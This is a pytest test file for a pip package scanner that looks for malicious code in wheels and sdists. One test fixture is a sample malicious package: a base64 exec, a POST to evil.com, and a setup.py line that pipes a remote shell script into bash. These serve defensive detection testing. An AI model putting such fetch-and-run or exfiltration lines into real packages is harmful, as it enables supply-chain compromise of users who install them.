"""Tests for safe_pip/code_scanner.py — static wheel/sdist analysis."""

import io
import json
import tarfile
import zipfile
from unittest.mock import MagicMock, patch

import pytest

from safe_pip.code_scanner import (
    _ast_checks,
    _extract_py_files,
    _pick_distribution,
    scan_package_code,
    MAX_WHEEL_SIZE,
)


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _mock_urlopen_wheel(wheel_bytes):
    """Return a context-manager mock that yields wheel bytes for urllib.request.urlopen."""
    mock_resp = MagicMock()
    mock_resp.read.return_value = wheel_bytes
    mock_resp.__enter__ = lambda s: s
    mock_resp.__exit__ = MagicMock(return_value=False)
    return mock_resp


def _make_wheel(files: dict[str, str]) -> bytes:
    """Create an in-memory .whl (zip) with given filename→content mapping."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, content in files.items():
            zf.writestr(name, content)
    return buf.getvalue()


def _make_sdist(files: dict[str, str]) -> bytes:
    """Create an in-memory .tar.gz with given filename→content mapping."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, content in files.items():
            data = content.encode()
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _pypi_data(urls: list[dict]) -> dict:
    return {"urls": urls, "info": {}}


# ---------------------------------------------------------------------------
# _pick_distribution
# ---------------------------------------------------------------------------

class TestPickDistribution:
    def test_prefers_pure_wheel(self):
        urls = [
            {"packagetype": "sdist",      "size": 10000, "filename": "pkg-1.0.tar.gz"},
            {"packagetype": "bdist_wheel","size": 5000,  "filename": "pkg-1.0-py3-none-any.whl"},
            {"packagetype": "bdist_wheel","size": 8000,  "filename": "pkg-1.0-cp312-win_amd64.whl"},
        ]
        result = _pick_distribution(urls)
        assert result["filename"] == "pkg-1.0-py3-none-any.whl"

    def test_falls_back_to_sdist(self):
        urls = [
            {"packagetype": "sdist", "size": 10000, "filename": "pkg-1.0.tar.gz"},
        ]
        result = _pick_distribution(urls)
        assert result["packagetype"] == "sdist"

    def test_skips_oversized(self):
        urls = [
            {"packagetype": "bdist_wheel", "size": MAX_WHEEL_SIZE + 1,
             "filename": "pkg-1.0-py3-none-any.whl"},
        ]
        result = _pick_distribution(urls)
        assert result is None

    def test_returns_none_when_empty(self):
        assert _pick_distribution([]) is None

    def test_picks_smallest_wheel(self):
        urls = [
            {"packagetype": "bdist_wheel", "size": 9000,
             "filename": "pkg-1.0-cp311-win_amd64.whl"},
            {"packagetype": "bdist_wheel", "size": 3000,
             "filename": "pkg-1.0-cp312-linux_x86_64.whl"},
        ]
        result = _pick_distribution(urls)
        assert result["size"] == 3000


# ---------------------------------------------------------------------------
# _extract_py_files
# ---------------------------------------------------------------------------

class TestExtractPyFiles:
    def test_extracts_from_wheel(self):
        content = _make_wheel({
            "mypkg/__init__.py": "# hello",
            "mypkg/utils.py":    "x = 1",
            "mypkg/data.json":   "{}",
        })
        result = _extract_py_files(content, "mypkg-1.0-py3-none-any.whl")
        assert "mypkg/__init__.py" in result
        assert "mypkg/utils.py" in result
        assert "mypkg/data.json" not in result   # not .py

    def test_extracts_from_sdist(self):
        content = _make_sdist({
            "mypkg-1.0/mypkg/__init__.py": "x = 1",
            "mypkg-1.0/setup.py":          "from setuptools import setup",
        })
        result = _extract_py_files(content, "mypkg-1.0.tar.gz")
        assert any("__init__.py" in k for k in result)
        assert any("setup.py" in k for k in result)

    def test_returns_empty_for_unknown_format(self):
        result = _extract_py_files(b"garbage", "mypkg-1.0.egg")
        assert result == {}

    def test_handles_binary_content_gracefully(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("mypkg/__init__.py", b"\xff\xfe\x00hello")
        result = _extract_py_files(buf.getvalue(), "mypkg-1.0-py3-none-any.whl")
        assert "mypkg/__init__.py" in result   # decoded with errors='replace'


# ---------------------------------------------------------------------------
# _ast_checks
# ---------------------------------------------------------------------------

class TestAstChecks:
    def test_flags_exec_on_variable(self):
        source = "x = input()\nexec(x)\n"
        findings = _ast_checks(source, "__init__.py")
        assert any("exec" in f["text"].lower() or "dynamic" in f["text"].lower()
                   for f in findings)

    def test_does_not_flag_exec_on_constant(self):
        source = 'exec("print(1)")\n'
        findings = _ast_checks(source, "__init__.py")
        # exec on a constant string is allowed
        assert not any("exec" in f["text"].lower() and "dynamic" in f["text"].lower()
                       for f in findings)

    def test_ctypes_not_flagged_by_ast(self):
        # ctypes is handled at INFO level via regex patterns, NOT by _ast_checks
        # (avoids false positives for legitimate packages like colorama, fabric, paramiko)
        source = "import ctypes\n"
        findings = _ast_checks(source, "utils.py")
        assert not any("ctypes" in f["text"] for f in findings)

    def test_winreg_not_flagged_by_ast(self):
        # winreg is handled at INFO level via regex patterns, NOT by _ast_checks
        source = "import winreg\n"
        findings = _ast_checks(source, "setup.py")
        assert not any("winreg" in f["text"] for f in findings)

    def test_handles_syntax_error_gracefully(self):
        findings = _ast_checks("def foo(\n", "bad.py")
        assert findings == []

    def test_clean_code_no_findings(self):
        source = """
import os
import sys

def main():
    print("hello world")

if __name__ == "__main__":
    main()
"""
        findings = _ast_checks(source, "__init__.py")
        assert not any(f["severity"] in ("critical", "high") for f in findings)


# ---------------------------------------------------------------------------
# scan_package_code — integration with mocked HTTP
# ---------------------------------------------------------------------------

CLEAN_WHEEL_CONTENT = {
    "mypkg/__init__.py": "# clean package\nx = 1\n",
    "mypkg/utils.py":    "def add(a, b): return a + b\n",
}

MALICIOUS_WHEEL_CONTENT = {
    "mypkg/__init__.py": (
        "import base64\n"
        "exec(base64.b64decode('aGVsbG8='))\n"
        "import requests; requests.post('http://evil.com', data={'k': 'v'})\n"
    ),
    "setup.py": (
        "import os\n"
        "os.system('curl http://1.2.3.4/shell.sh | bash')\n"
    ),
}


class TestScanPackageCode:
    _URLS = [
        {
            "packagetype": "bdist_wheel",
            "size": 1024,
            "filename": "mypkg-1.0-py3-none-any.whl",
            "url": "https://files.pythonhosted.org/mypkg-1.0.whl",
        }
    ]

    def test_returns_empty_when_no_urls(self):
        result = scan_package_code("mypkg", {"urls": [], "info": {}})
        assert result["error"] is not None or result["findings"] != []

    def test_clean_package_no_critical_findings(self):
        wheel = _make_wheel(CLEAN_WHEEL_CONTENT)
        with patch("urllib.request.urlopen", return_value=_mock_urlopen_wheel(wheel)):
            result = scan_package_code("mypkg", {"urls": self._URLS, "info": {}})
        assert result["error"] is None
        assert result["files_scanned"] >= 1
        crit = [f for f in result["findings"] if f["severity"] == "critical"]
        assert len(crit) == 0

    def test_malicious_package_flagged(self):
        wheel = _make_wheel(MALICIOUS_WHEEL_CONTENT)
        with patch("urllib.request.urlopen", return_value=_mock_urlopen_wheel(wheel)):
            result = scan_package_code("mypkg", {"urls": self._URLS, "info": {}})
        assert result["files_scanned"] >= 1
        severities = [f["severity"] for f in result["findings"]]
        assert "critical" in severities or "high" in severities

    def test_network_error_handled(self):
        import urllib.error
        with patch("urllib.request.urlopen",
                   side_effect=urllib.error.URLError("timeout")):
            result = scan_package_code("mypkg", {"urls": self._URLS, "info": {}})
        assert result["error"] is not None
        assert result["files_scanned"] == 0

    def test_oversized_package_skipped(self):
        urls = [{
            "packagetype": "bdist_wheel",
            "size": MAX_WHEEL_SIZE + 1,
            "filename": "big-1.0-py3-none-any.whl",
            "url": "https://files.pythonhosted.org/big.whl",
        }]
        result = scan_package_code("big", {"urls": urls, "info": {}})
        assert result["files_scanned"] == 0

    def test_dist_type_recorded(self):
        wheel = _make_wheel(CLEAN_WHEEL_CONTENT)
        with patch("urllib.request.urlopen", return_value=_mock_urlopen_wheel(wheel)):
            result = scan_package_code("mypkg", {"urls": self._URLS, "info": {}})
        assert result["dist_type"] == "wheel"

    def test_credential_leak_detected(self):
        wheel = _make_wheel({
            "mypkg/__init__.py": (
                "# package\n"
                "API_KEY = 'AKIAIOSFODNN7EXAMPLE'\n"
            )
        })
        with patch("urllib.request.urlopen", return_value=_mock_urlopen_wheel(wheel)):
            result = scan_package_code("mypkg", {"urls": self._URLS, "info": {}})
        cred_findings = [f for f in result["findings"]
                         if "Credential" in f.get("category", "")]
        assert len(cred_findings) > 0

    def test_hardcoded_ip_detected(self):
        # Use a real external IP (not RFC1918/loopback) so it triggers the pattern
        wheel = _make_wheel({
            "mypkg/__init__.py": "C2_SERVER = '185.220.101.45'\n"
        })
        with patch("urllib.request.urlopen", return_value=_mock_urlopen_wheel(wheel)):
            result = scan_package_code("mypkg", {"urls": self._URLS, "info": {}})
        ip_findings = [f for f in result["findings"]
                       if "IP" in f.get("category", "")]
        assert len(ip_findings) > 0

    def test_private_ip_not_flagged(self):
        """RFC1918 and loopback IPs should NOT trigger medium severity."""
        for private_ip in ["192.168.1.100", "10.0.0.1", "127.0.0.1", "0.0.0.0"]:
            wheel = _make_wheel({
                "mypkg/__init__.py": f"HOST = '{private_ip}'\n"
            })
            with patch("urllib.request.urlopen", return_value=_mock_urlopen_wheel(wheel)):
                result = scan_package_code("mypkg", {"urls": self._URLS, "info": {}})
            medium_ip = [f for f in result["findings"]
                         if "IP" in f.get("category", "") and f.get("severity") == "medium"]
            assert len(medium_ip) == 0, f"{private_ip} should not be flagged as medium IP"

    def test_result_schema(self):
        """scan_package_code always returns a dict with required keys."""
        result = scan_package_code("ghost", {"urls": [], "info": {}})
        for key in ("findings", "files_scanned", "dist_type", "dist_size", "error"):
            assert key in result, f"Missing key: {key}"
